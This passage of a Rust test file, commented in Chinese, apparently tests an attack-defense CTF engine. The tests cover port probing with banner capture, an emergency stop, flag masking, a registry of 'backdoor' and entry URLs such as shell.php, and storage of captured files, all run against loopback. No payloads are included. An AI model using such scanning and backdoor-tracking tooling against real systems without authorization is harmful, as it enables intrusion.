                .any(|s| s.contains("缺席"))
        );
    }
    assert_eq!(t["notes"].as_array().unwrap().len(), 4);
}

/// masked_snippet 纯函数：命中段脱敏 + 明文不泄露 + 字符帽截断。
#[test]
fn masked_snippet_masks_secret_and_caps_length() {
    let re = regex::Regex::new(r"flag\{[^}]+\}").unwrap();
    let content = "before flag{SUPER_SECRET_VALUE} after\nnext line";
    let s = masked_snippet(content, &re, 120).expect("应命中");
    assert!(s.contains("***"), "命中段脱敏: {s}");
    assert!(!s.contains("SUPER_SECRET"), "明文不泄露: {s}");
    assert!(s.contains("before"), "行上下文保留: {s}");
    assert!(s.contains("after"), "行上下文保留: {s}");
    assert!(!s.contains("next line"), "不跨行: {s}");

    // 长行截断：帽 10 字符 + 省略号。
    let long = format!("{} flag{{X}} {}", "a".repeat(80), "b".repeat(40));
    let s2 = masked_snippet(&long, &re, 10).expect("应命中");
    let chars = s2.chars().count();
    assert_eq!(chars, 11, "帽 10 字符 + 省略号: {s2}");
    assert!(s2.ends_with('…'), "{s2}");

    // 不命中 = None。
    assert!(masked_snippet("no match here", &re, 10).is_none());
}

/// 种子表损坏/未知匹配类型 loud 拒（部署事故不静默空跑）。
#[test]
fn recon_seed_corruption_and_unknown_type_are_loud() {
    let env = make_env(None);
    let dir = env.config_dir.join("recon");
    std::fs::create_dir_all(&dir).unwrap();
    let engine = engine_at(&env, None, no_estop());

    // 未知匹配类型：点名类型与条目。
    std::fs::write(
        dir.join("fingerprints.json"),
        serde_json::json!({
            "table_version": 1,
            "markers": [
                {"kind": "lang", "name": "Bad", "match": {"type": "bogus", "value": "x"}}
            ]
        })
        .to_string(),
    )
    .unwrap();
    let err = engine.recon_run().unwrap_err();
    assert!(
        err.contains("匹配类型未知") && err.contains("bogus") && err.contains("Bad"),
        "{err}"
    );

    // 修指纹表、损坏敏感表：解析失败 loud（缺席才降级）。
    write_recon_seed_files(&env);
    std::fs::write(dir.join("sensitive.json"), "{bad json").unwrap();
    let err = engine.recon_run().unwrap_err();
    assert!(
        err.contains("侦察表解析失败") && err.contains("sensitive.json"),
        "{err}"
    );
    let err = engine.recon_tables().unwrap_err();
    assert!(err.contains("侦察表解析失败"), "{err}");
}

/// 端口族表 service 空串 = 表损坏 loud（缺省族推导会产出哑探测面）。
#[test]
fn probe_port_table_empty_service_is_loud() {
    let env = make_env(None);
    let dir = env.config_dir.join("recon");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("probe_ports.json"),
        serde_json::json!({
            "table_version": 1,
            "families": [{"port": 80, "service": "   ", "default": true, "banner": false}]
        })
        .to_string(),
    )
    .unwrap();
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "127.0.0.1").unwrap();
    let err = engine.probe_run(Some(&t.target_id), None).unwrap_err();
    assert!(err.contains("service 为空"), "{err}");
}

/// probe_run TCP 三态真链路（loopback 真监听）：open+banner / closed /
/// 基线 diff（opened/closed 命中）→ reset_suspected + 重置疑似事件；
/// probe_get 史册摘要。
#[test]
fn probe_run_tcp_states_baseline_diff_and_reset_event() {
    let env = make_env(None);
    let dir = env.config_dir.join("recon");
    std::fs::create_dir_all(&dir).unwrap();

    // 端口 A：真监听 + banner 服务（accept 后写首包）。
    let l1 = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let p1 = l1.local_addr().unwrap().port();
    let acceptor = std::thread::spawn(move || {
        // accept 后写 banner，随后连 listener 一起 drop（让端口变 closed）。
        if let Ok((s, _)) = l1.accept() {
            use std::io::Write as _;
            let _ = (&s).write_all(b"SSH-2.0-GC-Test\r\n");
        }
    });
    // 端口 B：先绑得端口号再 drop（run1 期间 closed）。
    let pb = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let p2 = pb.local_addr().unwrap().port();
    drop(pb);

    std::fs::write(
        dir.join("probe_ports.json"),
        serde_json::json!({
            "table_version": 1,
            "banner_grace_ms": 2000,
            "connect_timeout_ms": 4000,
            "families": [
                {"port": p1, "service": "ssh", "default": true, "banner": true},
                {"port": p2, "service": "http", "default": true, "banner": false}
            ]
        })
        .to_string(),
    )
    .unwrap();

    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "127.0.0.1").unwrap();

    // 首测：open+banner / closed；首测无基线（reset 恒 false）。
    let r1 = engine.probe_run(Some(&t.target_id), None).unwrap();
    assert_eq!(r1["target_id"], t.target_id);
    assert_eq!(r1["rows"].as_array().unwrap().len(), 2);
    let row1 = &r1["rows"][0];
    assert_eq!(row1["port"], p1);
    assert_eq!(row1["service"], "ssh");
    assert_eq!(row1["status"], "open");
    assert_eq!(row1["banner"], "SSH-2.0-GC-Test", "banner 去 \r\n 尾");
    let row2 = &r1["rows"][1];
    assert_eq!(row2["port"], p2);
    assert_eq!(row2["status"], "closed");
    assert!(row2.get("banner").is_none(), "closed 无 banner 键");
    assert_eq!(r1["reset_suspected"], false, "首测无基线");
    assert!(r1.get("baseline_created_ms").is_none());
    assert_eq!(r1["opened"].as_array().unwrap().len(), 0);
    assert_eq!(
        r1["closed"].as_array().unwrap().len(),
        0,
        "首测无基线——关闭明细空"
    );
    join_bounded(acceptor); // 确保 l1 已 drop（p1 现为 closed）

    // 端口 B 重新监听（run2 期间 open）。
    let l2 = (|| {
        for _ in 0..50 {
            if let Ok(l) = std::net::TcpListener::bind(("127.0.0.1", p2)) {
                return l;
            }
            std::thread::sleep(Duration::from_millis(20));
        }
        panic!("端口 {p2} 重绑失败");
    })();

    // 二测：p1 变 closed、p2 变 open → reset_suspected + 事件。
    let r2 = engine.probe_run(Some(&t.target_id), None).unwrap();
    assert_eq!(r2["reset_suspected"], true);
    assert_eq!(
        r2["baseline_created_ms"], r1["created_ms"],
        "基线指向上一份报告"
    );
    assert_eq!(
        r2["opened"],
        serde_json::json!([format!("{p2}(http)")]),
        "新开端口明细带服务名"
    );
    assert_eq!(
        r2["closed"],
        serde_json::json!([format!("{p1}(ssh)")]),
        "关闭端口明细带服务名"
    );
    assert_eq!(r2["banner_changed"].as_array().unwrap().len(), 0);
    drop(l2);

    let events = read_event_lines(&env);
    assert_eq!(events.len(), 1, "只发一条重置疑似事件");
    assert_eq!(
        events[0]["type"],
        crate::model::event_type::TARGET_RESET_SUSPECTED
    );
    assert_eq!(events[0]["target_id"], t.target_id);
    assert_eq!(events[0]["payload"]["opened"], r2["opened"]);
    assert_eq!(events[0]["payload"]["closed"], r2["closed"]);
    assert_eq!(events[0]["payload"]["report_created_ms"], r2["created_ms"]);

    // probe_get：最新全量 + 史册两轮摘要。
    let g = engine.probe_get(Some(&t.target_id)).unwrap();
    assert_eq!(g["target_id"], t.target_id);
    let latest = g["latest"].as_object().expect("最新报告在场");
    assert_eq!(latest["created_ms"], r2["created_ms"]);
    assert_eq!(latest["rows"].as_array().unwrap().len(), 2);
    assert_eq!(g["history_count"], 2);
    assert_eq!(g["history"][0]["open"], 1);
    assert_eq!(g["history"][0]["closed"], 1);
    assert_eq!(g["history"][0]["reset_suspected"], false, "首测无基线");
    assert_eq!(g["history"][1]["reset_suspected"], true);
    assert_eq!(g["history_skipped"], 0);

    // 史册破损行：跳过计数诚实。
    let hpath = paths_of(&env)
        .probes_dir()
        .join(format!("{}.history.jsonl", t.target_id));
    use std::io::Write as _;
    let mut hf = std::fs::OpenOptions::new()
        .append(true)
        .open(&hpath)
        .unwrap();
    writeln!(hf, "garbage line").unwrap();
    drop(hf);
    let g2 = engine.probe_get(Some(&t.target_id)).unwrap();
    assert_eq!(g2["history_skipped"], 1);
    assert_eq!(g2["history_count"], 2, "破损行不入史册");
}

/// probe 边界闸：本机拒 / 未知目标拒 / 显式空 ports 拒 / 表缺席无缺省族
/// 拒 / 禁用拒 / IPv6 与带端口 host 拒。
#[test]
fn probe_run_guards_local_ghost_empty_ports_absent_table_disabled_and_host_form() {
    let env = make_env(None); // 无 recon 种子——端口族表缺席形态
    let engine = engine_at(&env, None, no_estop());

    // 本机目标（缺省 = 当前目标）：探测面诚实拒。
    let e = engine.probe_get(None).unwrap_err();
    assert!(e.contains("本机"), "{e}");
    let e = engine.probe_run(None, None).unwrap_err();
    assert!(e.contains("本机"), "{e}");

    let t = engine.target_add("TeamA", "127.0.0.1").unwrap();
    let e = engine.probe_run(Some("tgt-ghost"), None).unwrap_err();
    assert!(e.contains("不存在"), "{e}");

    // 显式空数组：点名要么不传要么给端口。
    let e = engine
        .probe_run(Some(&t.target_id), Some(Vec::new()))
        .unwrap_err();
    assert!(e.contains("空数组"), "{e}");

    // 表缺席 + 未显式 ports：无默认探测集。
    let e = engine.probe_run(Some(&t.target_id), None).unwrap_err();
    assert!(e.contains("端口族表缺席"), "{e}");

    // host 形态闸（先于表装载——IPv6/带端口都拒）。
    let v6 = engine.target_add("V6Node", "fd00::1").unwrap();
    let e = engine.probe_run(Some(&v6.target_id), None).unwrap_err();
    assert!(e.contains("IPv6"), "{e}");
    let pf = engine.target_add("PortForm", "10.0.0.1:80").unwrap();
    let e = engine.probe_run(Some(&pf.target_id), None).unwrap_err();
    assert!(e.contains("带端口"), "{e}");

    // 禁用目标拒（停调度语义）。
    engine.target_disable(&t.target_id).unwrap();
    let e = engine.probe_run(Some(&t.target_id), None).unwrap_err();
    assert!(e.contains("已禁用"), "{e}");
    engine.target_enable(&t.target_id).unwrap();

    // 表缺席 + 显式 ports：容忍（族回落 tcp/无 banner）——真探测
    // loopback 未监听端口（绑后 drop 得确定性 closed）。
    let lt = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let p0 = lt.local_addr().unwrap().port();
    drop(lt);
    let r = engine
        .probe_run(Some(&t.target_id), Some(vec![p0]))
        .unwrap();
    let rows = r["rows"].as_array().unwrap();
    assert_eq!(rows.len(), 1);
    assert_eq!(rows[0]["port"], p0);
    assert_eq!(rows[0]["service"], "tcp", "族回落");
    assert_eq!(rows[0]["status"], "closed");
    assert!(rows[0].get("banner").is_none(), "回落族无 banner 采集");
}

/// filtered 态：不可路由保留地址（240.0.0.1，Class E）超时 = 状态不明。
#[test]
fn probe_run_unroutable_target_reports_filtered() {
    let env = make_env(None);
    let dir = env.config_dir.join("recon");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("probe_ports.json"),
        serde_json::json!({
            "table_version": 1,
            "connect_timeout_ms": 400,
            "families": [{"port": 1, "service": "probe", "default": true, "banner": false}]
        })
        .to_string(),
    )
    .unwrap();
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("Dark", "240.0.0.1").unwrap();
    let r = engine.probe_run(Some(&t.target_id), None).unwrap();
    let rows = r["rows"].as_array().unwrap();
    assert_eq!(rows.len(), 1);
    assert_eq!(
        rows[0]["status"], "filtered",
        "超时/不可达 = filtered（状态不明诚实语义）"
    );
}

/// estop 逐 chunk 前置检查：停车返回零行报告 + 诚实注记（报告照常落盘）。
#[test]
fn probe_run_estop_parks_with_note() {
    let env = make_env(None);
    let dir = env.config_dir.join("recon");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("probe_ports.json"),
        serde_json::json!({
            "table_version": 1,
            "families": [{"port": 80, "service": "http", "default": true, "banner": false}]
        })
        .to_string(),
    )
    .unwrap();
    let estop = Arc::new(AtomicBool::new(true));
    let engine = Engine::new(
        leak_host(None),
        Some(env.config_dir.clone()),
        Some(env.data_dir.clone()),
        estop,
    );
    let t = engine.target_add("TeamA", "127.0.0.1").unwrap();
    let r = engine.probe_run(Some(&t.target_id), None).unwrap();
    assert_eq!(r["rows"].as_array().unwrap().len(), 0, "停车零行");
    assert_eq!(r["reset_suspected"], false);
    assert!(
        r["notes"]
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|n| n.as_str())
            .any(|s| s.contains("急停命中")),
        "{:?}",
        r["notes"]
    );
    // 报告照常落盘（probe_get 可回读）。
    let g = engine.probe_get(Some(&t.target_id)).unwrap();
    assert!(g["latest"].is_object(), "停车报告持久化");
}

// ---------------------------------------------------------------------------
// 批次 C：入口/后门管理 + 缴获入库
// ---------------------------------------------------------------------------

/// entry 全生命周期 + 域检：add（kind/url/标题帽）→ list 投影（列表面不出
/// headers 与注记史）→ get 全量 → update（非绑定场不重置探活态、绑定场重置
/// unknown + 指纹变）→ note 追加史触帽裁最旧 + claim 单向 → delete + 缺席
/// 诚实拒。
#[test]
fn entry_lifecycle_and_domain_checks() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();

    // 域检面。
    let e = engine
        .entry_add(
            Some(&t.target_id),
            "trojan",
            "t",
            "http://x/",
            None,
            BTreeMap::new(),
            None,
            None,
            None,
        )
        .unwrap_err();
    assert!(e.contains("未知入口形态"), "{e}");
    let e = engine
        .entry_add(
            Some(&t.target_id),
            "entry",
            "t",
            "ftp://x/",
            None,
            BTreeMap::new(),
            None,
            None,
            None,
        )
        .unwrap_err();
    assert!(e.contains("http(s)"), "{e}");
    let e = engine
        .entry_add(
            Some(&t.target_id),
            "entry",
            &"长".repeat(129),
            "http://x/",
            None,
            BTreeMap::new(),
            None,
            None,
            None,
        )
        .unwrap_err();
    assert!(e.contains("超帽"), "{e}");
    let e = engine
        .entry_add(
            Some("tgt-ghost"),
            "entry",
            "t",
            "http://x/",
            None,
            BTreeMap::new(),
            None,
            None,
            None,
        )
        .unwrap_err();
    assert!(e.contains("不存在"), "{e}");

    // add：backdoor + method 归一 + headers/body/trigger。
    let mut h = BTreeMap::new();
    h.insert("X-Gc".to_string(), "1".to_string());
    let v = engine
        .entry_add(
            Some(&t.target_id),
            "backdoor",
            "上传后门",
            "http://10.0.0.7/upload.php",
            Some("post"),
            h,
            Some("a=1"),
            Some("触发语"),
            None,
        )
        .unwrap();
    assert_eq!(v["kind"], "backdoor");
    assert_eq!(v["method"], "POST", "method 大写归一");
    assert_eq!(v["origin"], "manual");
    assert_eq!(v["probe"]["status"], "unknown");
    let eid = v["entry_id"].as_str().unwrap().to_string();

    // list 投影：notes_count 在场、headers/notes 史不出列表面；kind 过滤。
    let l = engine
        .entry_list(Some(&t.target_id), Some("backdoor"))
        .unwrap();
    assert_eq!(l["count"], 1);
    let row = &l["items"][0];
    assert!(row.get("headers").is_none(), "列表面不出 headers");
    assert!(row.get("notes").is_none(), "列表面不出注记史");
    assert_eq!(row["notes_count"], 0);
    let l2 = engine
        .entry_list(Some(&t.target_id), Some("entry"))
        .unwrap();
    assert_eq!(l2["count"], 0, "kind 过滤");

    // get 全量（headers/指纹/模板全字段在场）。
    let g = engine.entry_get(&eid).unwrap();
    assert_eq!(g["headers"]["X-Gc"], "1");
    assert_eq!(g["body_template"], "a=1");
    assert_eq!(g["trigger_template"], "触发语");
    assert_eq!(g["probe_fp"].as_str().unwrap().len(), 32, "指纹 md5 hex");

    // update 非绑定场（title）：探活态不重置。先伪造盘上 alive 态。
    let epath = paths_of(&env).entries_dir().join(format!("{eid}.json"));
    let mut e1: crate::model::Entry =
        serde_json::from_str(&std::fs::read_to_string(&epath).unwrap()).unwrap();
    e1.probe.status = "alive".into();
    e1.probe.http_code = Some(200);
    let fp_before = e1.probe_fp.clone();
    std::fs::write(&epath, serde_json::to_string(&e1).unwrap()).unwrap();
    engine
        .entry_update(&eid, Some("新标题"), None, None, None, None, None, None)
        .unwrap();
    let g2 = engine.entry_get(&eid).unwrap();
    assert_eq!(g2["title"], "新标题");
    assert_eq!(g2["probe"]["status"], "alive", "非绑定场编辑不重置探活态");

    // update 绑定场（url）：探活态重置 unknown + 指纹变。
    let g3 = engine
        .entry_update(
            &eid,
            None,
            Some("http://10.0.0.7/shell.php"),
            None,
            None,
            None,
            None,
            None,
        )
        .unwrap();
    assert_eq!(g3["probe"]["status"], "unknown", "绑定场编辑重置探活态");
    assert_eq!(g3["url"], "http://10.0.0.7/shell.php");
    assert_ne!(g3["probe_fp"], fp_before, "绑定场变更 → 指纹变");

    // note 追加史 + claim 单向 + 无操作拒 + 触帽裁最旧。
    engine.entry_note(&eid, "已验证可用", false).unwrap();
    let n2 = engine.entry_note(&eid, "", true).unwrap();
    assert_eq!(n2["claimed"], true, "claim 单向认领");
    assert!(
        engine.entry_note(&eid, "   ", false).is_err(),
        "note 空且不认领 = 无操作拒"
    );
    for i in 0..55 {
        engine.entry_note(&eid, &format!("n{i}"), false).unwrap();
    }
    let n3 = engine.entry_get(&eid).unwrap();
    let notes = n3["notes"].as_array().unwrap();
    assert_eq!(notes.len(), 50, "注记史帽 50");
    assert_eq!(notes[0], "n5", "触帽裁最旧（前 5 条已滚出）");
    assert_eq!(notes[49], "n54");

    // delete + 缺席诚实拒。
    let d = engine.entry_delete(&eid).unwrap();
    assert_eq!(d["deleted"], true);
    assert!(engine.entry_get(&eid).is_err());
    assert!(engine.entry_delete(&eid).is_err(), "缺席诚实拒不幂等假成功");
}

/// entry_probe 真链路：loopback 真监听 → alive（code 在场）；closed 端口 →
/// dead（原因链入 error）；estop 冻结拒。
#[test]
fn entry_probe_alive_dead_and_estop() {
    let env = make_env(None);
    let estop = Arc::new(AtomicBool::new(false));
    let engine = engine_at(&env, None, estop.clone());

    // 端点：真监听 + 固定 200 响应。
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap();
    std::thread::spawn(move || {
        if let Ok((mut s, _)) = listener.accept() {
            use std::io::{Read as _, Write as _};
            let mut buf = [0u8; 4096];
            let _ = s.read(&mut buf);
            let _ = s.write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok");
        }
    });

    let t = engine.target_add("TeamA", "127.0.0.1").unwrap();
    let v = engine
        .entry_add(
            Some(&t.target_id),
            "entry",
            "探活面",
            &format!("http://{addr}/"),
            None,
            BTreeMap::new(),
            None,
            None,
            None,
        )
        .unwrap();
    let eid = v["entry_id"].as_str().unwrap().to_string();

    let r = engine.entry_probe(&eid).unwrap();
    assert_eq!(r["probe"]["status"], "alive");
    assert_eq!(r["probe"]["http_code"], 200);
    assert_eq!(r["invalidated"], false);
    let g = engine.entry_get(&eid).unwrap();
    assert_eq!(g["probe"]["status"], "alive", "探活态落盘");

    // dead：绑后 drop 的端口。
    let l2 = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let p2 = l2.local_addr().unwrap().port();
    drop(l2);
    let v2 = engine
        .entry_add(
            Some(&t.target_id),
            "entry",
            "死口",
            &format!("http://127.0.0.1:{p2}/"),
            None,
            BTreeMap::new(),
            None,
            None,
            None,
        )
        .unwrap();
    let eid2 = v2["entry_id"].as_str().unwrap().to_string();
    let r2 = engine.entry_probe(&eid2).unwrap();
    assert_eq!(r2["probe"]["status"], "dead");
    assert!(
        r2["probe"]["error"].as_str().unwrap().contains("请求失败"),
        "传输失败原因链入 error: {:?}",
        r2["probe"]["error"]
    );

    // estop 冻结拒（探活 = 主动网络行为）。
    estop.store(true, Ordering::SeqCst);
    let e = engine.entry_probe(&eid).unwrap_err();
    assert!(e.contains("急停冻结"), "{e}");
    estop.store(false, Ordering::SeqCst);

    // 不存在句柄诚实拒。
    assert!(
        engine
            .entry_probe("ent-ghost")
            .unwrap_err()
            .contains("不存在")
    );
}

/// entry_send：entry_id 预填（缺省场从入口字段来）+ 自由覆盖 + 无 url 拒
/// + 响应预览（code/body）。
#[test]
fn entry_send_prefill_and_freeform() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());

    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap();
    // 循环 accept（entry_send 三连发同一端点；测试结束线程阻塞在 accept
    // 泄漏——测试进程内可接受）。读齐头 + Content-Length 体再回话（GET 带
    // 体时单读 + drop 会留未读字节 → RST 掐死响应）。
    std::thread::spawn(move || {
        use std::io::{Read as _, Write as _};
        for mut s in listener.incoming().flatten() {
            let mut buf = Vec::new();
            let mut tmp = [0u8; 4096];
            loop {
                let hend = buf.windows(4).position(|w| w == b"\r\n\r\n");
                let need = match hend {
                    None => None,
                    Some(h) => {
                        let head = String::from_utf8_lossy(&buf[..h]).to_ascii_lowercase();
                        Some(
                            head.lines()
                                .find_map(|l| l.strip_prefix("content-length:"))
                                .and_then(|v| v.trim().parse::<usize>().ok())
                                .unwrap_or(0),
                        )
                    }
                };
                if let (Some(h), Some(n)) = (hend, need)
                    && buf.len() - h - 4 >= n
                {
                    break;
                }
                match s.read(&mut tmp) {
                    Ok(0) | Err(_) => break,
                    Ok(k) => buf.extend_from_slice(&tmp[..k]),
                }
            }
            let _ = s.write_all(b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n\r\nhello-gc");
            let _ = s.flush();
        }
    });

    let t = engine.target_add("TeamA", "127.0.0.1").unwrap();
    let v = engine
        .entry_add(
            Some(&t.target_id),
            "entry",
            "编辑器预填面",
            &format!("http://{addr}/"),
            None,
            BTreeMap::new(),
            Some("orig-body"),
            None,
            None,
        )
        .unwrap();
    let eid = v["entry_id"].as_str().unwrap().to_string();

    // 纯预填：只给 entry_id。
    let r = engine
        .entry_send(Some(&eid), None, None, None, None)
        .unwrap();
    assert_eq!(r["code"], 200);
    assert_eq!(r["body"], "hello-gc");

    // 自由覆盖：method/url/body 换掉仍打同一端点（回话端点不校验路径）。
    let r2 = engine
        .entry_send(
            Some(&eid),
            Some("POST"),
            Some(&format!("http://{addr}/x")),
            None,
            Some("k=v"),
        )
        .unwrap();
    assert_eq!(r2["code"], 200);

    // 无 entry_id 无 url = 拒。
    let e = engine.entry_send(None, None, None, None, None).unwrap_err();
    assert!(e.contains("url 不能为空"), "{e}");

    // 不存在句柄拒。
    assert!(
        engine
            .entry_send(Some("ent-ghost"), None, None, None, None)
            .unwrap_err()
            .contains("不存在")
    );
}

/// capture 全生命周期：add（b64 解码 / 域检 / sanitize / 字节帽 / 空内容拒）
/// → list → confirm（origin=capture + title 缺省=缴获名 + confirmed_entry_id
/// 回填）→ 重复确认拒。
#[test]
fn capture_lifecycle_confirm_and_domain_checks() {
    use base64::Engine as _;
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();

    let b64s = |b: &[u8]| -> String { base64::engine::general_purpose::STANDARD.encode(b) };
    let e = engine
        .capture_add(Some(&t.target_id), "video", "x", &b64s(b"p"), None, None)
        .unwrap_err();
    assert!(e.contains("未知缴获形态"), "{e}");
    let e = engine
        .capture_add(Some(&t.target_id), "file", "x", "!!!not-b64!!!", None, None)
        .unwrap_err();
    assert!(e.contains("base64"), "{e}");
    let e = engine
        .capture_add(Some(&t.target_id), "file", "x", &b64s(b""), None, None)
        .unwrap_err();
    assert!(e.contains("为空"), "{e}");
    let e = engine
        .capture_add(
            Some(&t.target_id),
            "file",
            "x",
            &b64s(&vec![b'p'; 256 * 1024 + 1]),
            None,
            None,
        )
        .unwrap_err();
    assert!(e.contains("超帽"), "{e}");
    let e = engine
        .capture_add(
            Some(&t.target_id),
            "file",
            "x",
            &b64s(b"p"),
            None,
            Some("alien"),
        )
        .unwrap_err();
    assert!(e.contains("未知缴获来源"), "{e}");
    let e = engine
        .capture_add(Some(&t.target_id), "file", "///", &b64s(b"p"), None, None)
        .unwrap_err();
    assert!(e.contains("sanitize 后为空"), "{e}");

    // add happy path：名 sanitize + 来源缺省 tool。
    let c = engine
        .capture_add(
            Some(&t.target_id),
            "file",
            "审 计/日志.txt",
            &b64s(b"captured-payload"),
            Some("现场取证"),
            None,
        )
        .unwrap();
    assert_eq!(c["name"], "审_计_日志.txt", "非常用字符替换 _");
    assert_eq!(c["status"], "stored");
    assert_eq!(c["source"], "tool");
    let cid = c["capture_id"].as_str().unwrap().to_string();

    // 内容旁车落盘（字节一致）。
    let cpath = paths_of(&env)
        .captures_dir()
        .join(c["rel_path"].as_str().unwrap());
    assert_eq!(
        std::fs::read(&cpath).unwrap(),
        b"captured-payload",
        "内容旁车字节一致"
    );

    // list。
    let l = engine.capture_list(Some(&t.target_id)).unwrap();
    assert_eq!(l["count"], 1);
    assert_eq!(l["items"][0]["capture_id"], cid);

    // confirm：url 必填。
    let e = engine
        .capture_confirm(&cid, "   ", None, None, None, BTreeMap::new(), None, None)
        .unwrap_err();
    assert!(e.contains("不能为空"), "{e}");

    // confirm happy：origin=capture + title 缺省=缴获名 + capture 回填。
    let cf = engine
        .capture_confirm(
            &cid,
            "http://10.0.0.7/up.php",
            None,
            None,
            Some("post"),
            BTreeMap::new(),
            None,
            None,
        )
        .unwrap();
    let entry = &cf["entry"];
    assert_eq!(entry["origin"], "capture");
    assert_eq!(entry["origin_ref"], cid);
    assert_eq!(entry["title"], "审_计_日志.txt", "title 缺省=缴获名");
    assert_eq!(entry["method"], "POST");
    assert_eq!(entry["kind"], "entry", "kind 缺省 entry");
    let eid = entry["entry_id"].as_str().unwrap().to_string();

    let l2 = engine.capture_list(Some(&t.target_id)).unwrap();
    assert_eq!(l2["items"][0]["status"], "confirmed");
    assert_eq!(l2["items"][0]["confirmed_entry_id"], eid);

    // 重复确认诚实拒（一缴获一入口）。
    let e = engine
        .capture_confirm(
            &cid,
            "http://x/",
            None,
            None,
            None,
            BTreeMap::new(),
            None,
            None,
        )
        .unwrap_err();
    assert!(e.contains("一缴获一入口"), "{e}");

    // 确认转的入口在入口清单里（同目标）。
    let el = engine.entry_list(Some(&t.target_id), None).unwrap();
    assert_eq!(el["count"], 1);
}

/// render_target_context：机械渲染（当前目标行恒在；入口/缴获摘要段在数据
/// 在场时出现；入口帽 8 行；空态零段）。
#[test]
fn target_context_renders_entries_and_captures() {
    use base64::Engine as _;
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    engine.target_select(&t.target_id).unwrap();

    // 空态：当前目标行在，无入口/缴获段。
    let s0 = engine.render_target_context();
    assert!(s0.contains("当前目标: TeamA"), "{s0}");
    assert!(!s0.contains("入口清单"), "{s0}");
    assert!(!s0.contains("缴获摘要"), "{s0}");

    // 数据面：3 入口 + 2 缴获。
    for i in 0..3 {
        engine
            .entry_add(
                Some(&t.target_id),
                "entry",
                &format!("入口{i}"),
                &format!("http://10.0.0.7/p{i}.php"),
                None,
                BTreeMap::new(),
                None,
                None,
                None,
            )
            .unwrap();
    }
    let b64 = base64::engine::general_purpose::STANDARD.encode("x");
    engine
        .capture_add(Some(&t.target_id), "file", "c1.txt", &b64, None, None)
        .unwrap();
    engine
        .capture_add(
            Some(&t.target_id),
            "response",
            "c2.txt",
            &b64,
            None,
            Some("manual"),
        )
        .unwrap();
    let s = engine.render_target_context();
    assert!(s.contains("入口清单（3"), "{s}");
    assert!(s.contains("缴获摘要（2"), "{s}");
    assert!(s.contains("入口2"), "{s}");
    assert!(s.contains("[file] c1.txt（stored）"), "{s}");
    assert!(s.contains("[response] c2.txt（stored）"), "{s}");

    // 帽 8：建到 10 入口 → 渲染只出最新 8。
    for i in 3..10 {
        engine
            .entry_add(
                Some(&t.target_id),
                "backdoor",
                &format!("bd{i}"),
                &format!("http://10.0.0.7/b{i}.php"),
                None,
                BTreeMap::new(),
                None,
                None,
                None,
            )
            .unwrap();
    }
    let s2 = engine.render_target_context();
    let entry_lines = s2
        .lines()
        .filter(|l| l.starts_with("- [entry]") || l.starts_with("- [backdoor]"))
        .count();
    assert_eq!(entry_lines, 8, "入口摘要帽 8 行");
    assert!(s2.contains("入口清单（10"), "计数如实报总数");
}

// ---------------------------------------------------------------------------
// 批次 D（二）：得分物台账 / 提交链 / 提交通道 / 规则试跑与调优统计
// ---------------------------------------------------------------------------

/// 带凭据槽的引擎装配（提交通道用例——假宿主 vtable 注入假 secret_get）。
fn engine_with(
    env: &TestEnv,
    llm: Option<FakeLlmFn>,
    secret: Option<FakeSecretFn>,
    estop: Arc<AtomicBool>,
) -> Arc<Engine> {
    Engine::new(
        leak_host_with(llm, secret),
        Some(env.config_dir.clone()),
        Some(env.data_dir.clone()),
        estop,
    )
}

/// 专属计数凭据槽（「一次取回全批共用」断言专用——SECRET_CALLS 是并行
/// 用例共享的全局计数，别的用例会往里加数，不能拿来做等值断言）。
static TOKEN_CALLS: AtomicUsize = AtomicUsize::new(0);

extern "C" fn fake_secret_counted(
    _name: *const c_char,
    _alias: *const c_char,
    out: *mut *mut c_char,
) -> i32 {
    TOKEN_CALLS.fetch_add(1, Ordering::SeqCst);
    let s = CString::new("TOKEN-VALUE").unwrap();
    unsafe { *out = s.into_raw() };
    0
}

/// 死端口（绑后 drop——确定性连接拒）。
fn dead_port() -> u16 {
    let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let p = l.local_addr().unwrap().port();
    drop(l);
    p
}

/// 计分端点假服务：循环 accept，读齐请求头 + Content-Length 体，回固定
/// 200，把原始请求串送进通道（断言占位符替换面）。`on_request` 以请求
/// 序号（从 1 起）在**回话之前**回调——estop 半途置位用（确定性：引擎
/// 收到响应后才检查下一项的前置闸）。
fn spawn_score_server(
    on_request: impl Fn(usize) + Send + 'static,
) -> (std::net::SocketAddr, std::sync::mpsc::Receiver<String>) {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap();
    let (tx, rx) = std::sync::mpsc::channel::<String>();
    std::thread::spawn(move || {
        use std::io::{Read as _, Write as _};
        let mut n = 0usize;
        for stream in listener.incoming() {
            let Ok(mut s) = stream else { continue };
            let _ = s.set_read_timeout(Some(Duration::from_secs(10)));
            let mut raw = Vec::new();
            let mut buf = [0u8; 8192];
            let mut head_end = None;
            // 请求可能分多次 read 到达——读到头部终结符为止（不带 timeout
            // 的阻塞读在请求残缺时会把线程挂死）。
            loop {
                let got = match s.read(&mut buf) {
                    Ok(0) => break,
                    Ok(k) => k,
                    Err(_) => break,
                };
                raw.extend_from_slice(&buf[..got]);
